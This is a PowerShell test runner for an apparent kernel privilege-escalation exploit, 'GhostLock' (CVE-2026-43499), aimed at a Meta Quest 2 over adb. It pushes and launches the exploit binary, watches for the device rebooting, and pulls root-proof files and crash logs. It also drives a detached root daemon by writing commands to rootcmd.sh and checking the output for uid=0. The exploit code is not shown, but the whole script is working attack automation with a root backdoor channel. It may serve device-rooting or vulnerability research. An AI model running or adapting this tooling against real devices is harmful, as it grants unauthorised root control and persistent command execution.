<#
.SYNOPSIS
  Quest 2 v66 GhostLock (CVE-2026-43499) long-flow test runner.

.DESCRIPTION
  Modes:
    Query : read-only device state snapshot only (safe; no exploit launch).
    Run   : full flow -- push gl_v66, clear stale artifacts, launch
            `./gl_v66 root` (THROWS THE KERNEL EXPLOIT; user runs this),
            monitor adb disconnect/reboot, wait for reconnect, snapshot post
            state, pull logs/proofs, collect crash evidence, and test the
            detached root command channel (rootd.pid / rootcmd.sh).
    All   : Query first, then Run (default).

  Everything is logged under gl_v66\logs\run-<timestamp>\ (transcript.log plus
  every pulled artifact).

.EXAMPLE
  powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\Run-GhostLockV66.ps1 -Mode Query
  powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\Run-GhostLockV66.ps1 -Mode Run
#>
param(
  [ValidateSet('Query','Run','All')]
  [string]$Mode = 'All',
  [string]$Serial = 'YOUR_DEVICE_SERIAL',
  [string]$Adb = 'C:\platform-tools\adb.exe',
  [string]$Binary = '',
  [int]$GlHold = 20,
  [int]$ReconnectTimeoutSec = 300,
  [string]$LogDir = ''
)

$ErrorActionPreference = 'Continue'

if (-not $Binary) { $Binary = Join-Path $PSScriptRoot 'exploit_gl_v66' }
if (-not $LogDir) { $LogDir = Join-Path $PSScriptRoot 'logs' }

$stamp  = Get-Date -Format 'yyyyMMdd-HHmmss'
$RunDir = Join-Path $LogDir ("run-" + $stamp)
New-Item -ItemType Directory -Force -Path $RunDir | Out-Null
$script:LogFile = Join-Path $RunDir 'transcript.log'

function Log([string]$m) {
  $line = "[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss.fff'), $m
  Write-Host $line
  Add-Content -LiteralPath $script:LogFile -Value $line -Encoding UTF8
}

function Save-Text([string]$name, [string]$text) {
  $p = Join-Path $RunDir $name
  Set-Content -LiteralPath $p -Value $text -Encoding UTF8
  return $p
}

function Adb-Shell([string]$cmd, [int]$timeoutSec = 30) {
  $o = Join-Path $RunDir ('_ao_' + [guid]::NewGuid().ToString('N') + '.txt')
  $e = Join-Path $RunDir ('_ae_' + [guid]::NewGuid().ToString('N') + '.txt')
  try {
    $p = Start-Process -FilePath $Adb -ArgumentList @('-s', $Serial, 'shell', $cmd) -PassThru -NoNewWindow -RedirectStandardOutput $o -RedirectStandardError $e
    $done = $false
    try { $done = $p.WaitForExit($timeoutSec * 1000) } catch {}
    if (-not $done) { try { $p.Kill() } catch {} }
    $out = ''
    if (Test-Path -LiteralPath $o) { $out += (Get-Content -LiteralPath $o -Raw -ErrorAction SilentlyContinue) }
    if (Test-Path -LiteralPath $e) {
      $err = Get-Content -LiteralPath $e -Raw -ErrorAction SilentlyContinue
      if ($err) { $out += $err }
    }
    if (-not $done) { $out += "`n[adb shell timeout after $timeoutSec s]" }
    return $out
  } finally {
    Remove-Item -LiteralPath $o, $e -Force -ErrorAction SilentlyContinue
  }
}

function Test-Online {
  try {
    $d = (& $Adb devices 2>$null | Out-String)
    return ($d -match ('(?m)^' + [regex]::Escape($Serial) + '\s+device\b'))
  } catch { return $false }
}

function Get-State-Snapshot([string]$tag) {
  if (-not (Test-Online)) { Log "[state:$tag] device OFFLINE"; return }
  $cmd = 'echo BOOT=$(cat /proc/sys/kernel/random/boot_id); ' +
         'echo BOOTREASON=$(getprop ro.boot.bootreason); ' +
         'echo UPTIME=$(cat /proc/uptime); ' +
         'echo ENFORCE=$(cat /sys/fs/selinux/enforce 2>&1); ' +
         'echo ID=$(id 2>&1); ' +
         'echo INCR=$(getprop ro.build.version.incremental); ' +
         'echo KERNEL=$(uname -r); ' +
         'echo SLOT=$(getprop ro.boot.slot_suffix); ' +
         'echo GLLOG=$(ls -l /data/local/tmp/gl_v66.log 2>&1); ' +
         'echo PROOF=$(ls -l /data/local/tmp/rootproof 2>&1); ' +
         'echo PROOFTXT=$(ls -l /data/local/tmp/rootproof.txt 2>&1); ' +
         'echo ROOTD=$(ls -l /data/local/tmp/rootd.pid 2>&1); ' +
         'echo ROOTDOUT=$(ls -l /data/local/tmp/rootout 2>&1)'
  $out = Adb-Shell $cmd
  Save-Text ("state-" + $tag + ".txt") $out | Out-Null
  Log ("[state:$tag]`n" + $out.Trim())
}

function Collect-Artifacts([string]$tag) {
  foreach ($f in @('gl_v66.log','gl_v66.out','rootproof.txt','rootproof','rootd.pid','rootout','rootcmd.sh','rootcmd.run')) {
    $local = Join-Path $RunDir ($tag + '-' + $f)
    $po = (& $Adb -s $Serial pull "/data/local/tmp/$f" $local 2>&1 | Out-String)
    if (Test-Path -LiteralPath $local) {
      Log ("[pull] " + $f + " -> " + $local + " (" + (Get-Item -LiteralPath $local).Length + " bytes)")
      if ($f -in @('gl_v66.log','rootproof.txt','rootout','rootd.pid')) {
        $content = Get-Content -LiteralPath $local -Raw -ErrorAction SilentlyContinue
        if ($null -ne $content) { Log ("[pull:" + $f + "]`n" + $content.Trim()) }
      }
    } else {
      Log ("[pull] " + $f + " not present")
    }
  }
}

function Collect-CrashEvidence {
  $cmd = 'echo ==BOOTREASON; getprop ro.boot.bootreason; ' +
         'echo ==PROPS; getprop | grep -i -E ''bootreason|panic|watchdog|power_on|reboot''; ' +
         'echo ==PSTORE; ls -l /sys/fs/pstore /data/pstore 2>&1; ' +
         'echo ==LASTKMSG; ls -l /proc/last_kmsg 2>&1; cat /proc/last_kmsg 2>&1 | tail -c 4000; ' +
         'echo ==CRASHLOG; logcat -d -b crash -t 200 2>&1 | tail -80; ' +
         'echo ==ALLLOG; logcat -d -b all -t 600 2>&1 | grep -i -E ''watchdog|kernel panic|Oops|BUG:|reboot|shutdown|fatal'' | tail -60; ' +
         'echo ==END'
  $out = Adb-Shell $cmd 60
  Save-Text 'crash-evidence.txt' $out | Out-Null
  Log ("[crash-evidence]`n" + $out.Trim())
}

function Test-RootChannel {
  $exists = (Adb-Shell 'ls /data/local/tmp/rootd.pid 2>/dev/null' 10).Trim()
  if (-not $exists) { Log '[rootd] no rootd.pid (daemon not present)'; return $false }
  $ts = Get-Date -Format 'HHmmss'
  Log ("[rootd] daemon pid file: " + $exists + " (ts=$ts)")
  foreach ($f in @('rootproof.txt','rootproof','rootd.pid')) {
    $local = Join-Path $RunDir ("$ts-" + $f)
    & $Adb -s $Serial pull "/data/local/tmp/$f" $local 2>&1 | Out-Null
    if (Test-Path -LiteralPath $local) {
      Log ("[rootd-pull] " + $f + " (" + (Get-Item -LiteralPath $local).Length + " bytes)")
      if ($f -eq 'rootproof.txt') {
        $pc = Get-Content -LiteralPath $local -Raw -ErrorAction SilentlyContinue
        if ($null -ne $pc) { Log ("[rootd-pull:" + $f + "]`n" + $pc.Trim()) }
      }
    }
  }
  $rc = 'echo root-channel-test; id; echo context=$(cat /proc/self/attr/current); getenforce; echo boot=$(cat /proc/sys/kernel/random/boot_id); echo uptime=$(cat /proc/uptime); cat /data/local/tmp/rootproof.txt 2>&1; ls -lZ /data/local/tmp/rootproof.txt 2>&1; echo ==PSTORE; ls -lZ /sys/fs/pstore 2>&1; for f in /sys/fs/pstore/*; do echo ===$f; cat $f 2>&1; done; echo ==LASTKMSG; cat /proc/last_kmsg 2>&1; sync'
  Adb-Shell ("echo '" + $rc + "' > /data/local/tmp/rootcmd.sh; sync") 15 | Out-Null
  Start-Sleep -Seconds 4
  $out = Adb-Shell 'cat /data/local/tmp/rootout 2>&1' 15
  Save-Text ("root-channel-out-" + $ts + ".txt") $out | Out-Null
  $script:LastRootOut = $out
  Log ("[rootd] rootcmd result:`n" + $out.Trim())
  return $true
}

function Invoke-RunFlow {
  Log "================ RUN FLOW (binary=$Binary, GL_HOLD=$GlHold) ================"
  if (-not (Test-Path -LiteralPath $Binary)) { Log "[!] binary not found: $Binary"; return }
  $bi = Get-Item -LiteralPath $Binary
  $bh = (Get-FileHash -LiteralPath $Binary -Algorithm SHA256).Hash
  Log ("[local] binary size=" + $bi.Length + " sha256=" + $bh)
  Save-Text 'local-binary-info.txt' ("path=$Binary`r`nsize=" + $bi.Length + "`r`nsha256=$bh`r`n") | Out-Null

  if (-not (Test-Online)) { Log '[!] device offline before push, abort'; return }

  Log '[push] pushing gl_v66 ...'
  $pushOut = (& $Adb -s $Serial push $Binary /data/local/tmp/gl_v66 2>&1 | Out-String)
  Log ('[push] ' + $pushOut.Trim())
  $chmodOut = Adb-Shell 'chmod 755 /data/local/tmp/gl_v66; ls -l /data/local/tmp/gl_v66; sha256sum /data/local/tmp/gl_v66 2>&1' 20
  Log ('[push] remote: ' + $chmodOut.Trim())

  $clr = Adb-Shell 'rm -f /data/local/tmp/gl_v66.out /data/local/tmp/gl_v66.log /data/local/tmp/rootproof /data/local/tmp/rootproof.txt /data/local/tmp/rootout /data/local/tmp/rootcmd.sh /data/local/tmp/rootcmd.run /data/local/tmp/rootd.pid; echo cleaned' 20
  Log ('[clean] ' + $clr.Trim())

  $bootAtLaunch = ((Adb-Shell 'cat /proc/sys/kernel/random/boot_id' 10) -replace '\s','')
  Log "[launch] boot_id before launch = $bootAtLaunch"
  Save-Text 'boot-before.txt' $bootAtLaunch | Out-Null

  $stdoutLog = Join-Path $RunDir 'launch-stdout.txt'
  $stderrLog = Join-Path $RunDir 'launch-stderr.txt'
  $launchCmd = "cd /data/local/tmp && GL_HOLD=$GlHold ./gl_v66 root"
  Log ("[launch] adb -s $Serial shell `"$launchCmd`"")
  $launchAt = Get-Date
  $proc = Start-Process -FilePath $Adb -ArgumentList @('-s', $Serial, 'shell', $launchCmd) -PassThru -NoNewWindow -RedirectStandardOutput $stdoutLog -RedirectStandardError $stderrLog

  $deadline = $launchAt.AddSeconds($ReconnectTimeoutSec)
  $wentOffline = $false; $offlineAt = $null; $onlineAgainAt = $null
  $liveRootTried = $false
  $script:LastRootOut = ''
  while ((Get-Date) -lt $deadline) {
    $online = Test-Online
    if (-not $online -and -not $wentOffline) {
      $wentOffline = $true; $offlineAt = Get-Date
      Log ("[monitor] device went OFFLINE at " + $offlineAt.ToString('HH:mm:ss.fff') + " (launch +" + [int]((Get-Date) - $launchAt).TotalSeconds + "s)")
    }
    if ($wentOffline -and $online -and -not $onlineAgainAt) {
      $onlineAgainAt = Get-Date
      Log ("[monitor] device back ONLINE at " + $onlineAgainAt.ToString('HH:mm:ss.fff'))
    }
    if ($online -and -not $liveRootTried) {
      $rp = ''
      try { $rp = (& $Adb -s $Serial shell 'ls /data/local/tmp/rootd.pid 2>/dev/null' 2>$null | Out-String).Trim() } catch {}
      if ($rp) {
        $liveRootTried = $true
        Log ("[live] rootd.pid present at " + (Get-Date).ToString('HH:mm:ss.fff') + " (launch +" + [int]((Get-Date) - $launchAt).TotalSeconds + "s) -> immediate root channel test")
        Test-RootChannel | Out-Null
        Log ("[live] root channel test done at " + (Get-Date).ToString('HH:mm:ss.fff'))
      }
    }
    try { $proc.Refresh() } catch {}
    if ($proc.HasExited -and $online -and (-not $wentOffline -or $onlineAgainAt)) { break }
    Start-Sleep -Milliseconds 500
  }
  try { $proc.Refresh() } catch {}
  if (-not $proc.HasExited) {
    Log '[monitor] adb launcher still alive at deadline -> killing local adb client'
    try { $proc.Kill() } catch {}
  } else {
    Log ("[monitor] adb launcher exited code=" + $proc.ExitCode + " after " + [int]((Get-Date) - $launchAt).TotalSeconds + "s")
  }
  if (Test-Path -LiteralPath $stdoutLog) { $so = Get-Content -LiteralPath $stdoutLog -Raw -ErrorAction SilentlyContinue; if ($so) { Log ("[launch-stdout]`n" + $so.Trim()) } }
  if (Test-Path -LiteralPath $stderrLog) { $se = Get-Content -LiteralPath $stderrLog -Raw -ErrorAction SilentlyContinue; if ($se) { Log ("[launch-stderr]`n" + $se.Trim()) } }

  $rebootedWatch = ($wentOffline -and $onlineAgainAt)
  if ($wentOffline -and -not $onlineAgainAt) {
    Log '[monitor] device STILL offline at deadline; aborting post collection'
    return
  }
  if ($rebootedWatch) {
    Log ("[monitor] reboot detected by disconnect: offline " + $offlineAt.ToString('HH:mm:ss') + " -> online " + $onlineAgainAt.ToString('HH:mm:ss') + " (" + [int]($onlineAgainAt - $offlineAt).TotalSeconds + "s)")
    Start-Sleep -Seconds 8
  } else {
    Start-Sleep -Seconds 3
  }
  if (-not (Test-Online)) {
    Log '[monitor] device not online after wait; retrying up to 60s'
    for ($i = 0; $i -lt 120; $i++) { if (Test-Online) { break }; Start-Sleep -Milliseconds 500 }
  }

  $postBoot = ((Adb-Shell 'cat /proc/sys/kernel/random/boot_id' 15) -replace '\s','')
  Log "[monitor] boot_id after run = $postBoot (before=$bootAtLaunch) rebooted=$($postBoot -ne $bootAtLaunch)"
  Save-Text 'boot-after.txt' $postBoot | Out-Null

  Get-State-Snapshot 'post'
  Collect-Artifacts 'post'
  Collect-CrashEvidence
  Test-RootChannel

  $glLogPath = Join-Path $RunDir 'post-gl_v66.log'
  $proofPath = Join-Path $RunDir 'post-rootproof.txt'
  $glLog = ''
  if (Test-Path -LiteralPath $glLogPath) { $glLog = Get-Content -LiteralPath $glLogPath -Raw -ErrorAction SilentlyContinue }
  $proof = ''
  if (Test-Path -LiteralPath $proofPath) { $proof = Get-Content -LiteralPath $proofPath -Raw -ErrorAction SilentlyContinue }
  $summary = @()
  $summary += "run_dir=$RunDir"
  $summary += "before_boot_id=$bootAtLaunch"
  $summary += "after_boot_id=$postBoot"
  $summary += "rebooted=$($postBoot -ne $bootAtLaunch) (disconnect_watch=$rebootedWatch)"
  $summary += "gl_v66.log_r1_verified=$([bool]($glLog -match 'r1-verified'))"
  $summary += "gl_v66.log_r2_verified=$([bool]($glLog -match 'r2-verified'))"
  $summary += "gl_v66.log_child_exec=$([bool]($glLog -match 'child-exec'))"
  $summary += "gl_v66.log_main_exit=$([bool]($glLog -match 'main-exit'))"
  $summary += "rootproof_txt_pulled=$([bool](Test-Path -LiteralPath $proofPath))"
  $summary += "rootproof_txt_has_uid0=$([bool]($proof -match 'uid=0'))"
  $summary += "rootproof_txt_content=" + ($proof.Trim() -replace "`r?`n", ' | ')
  $summary += "live_root_tried=$liveRootTried"
  $summary += "live_rootout_has_uid0=$([bool]($script:LastRootOut -match 'uid=0'))"
  $summary += "live_rootout_content=" + ($script:LastRootOut.Trim() -replace "`r?`n", ' | ')
  $sumText = $summary -join "`r`n"
  Save-Text 'summary.txt' $sumText | Out-Null
  Log ("================ SUMMARY ================`n" + $sumText)
}

Log ("session start mode=$Mode serial=$Serial adb=$Adb")
if (-not (Test-Path -LiteralPath $Adb)) { Log "[!] adb not found: $Adb"; exit 2 }
if ($Mode -in @('Query','All')) {
  Log '---- QUERY: safe state snapshot ----'
  Get-State-Snapshot 'query'
}
if ($Mode -in @('Run','All')) {
  Invoke-RunFlow
}
Log ('done. transcript: ' + $script:LogFile)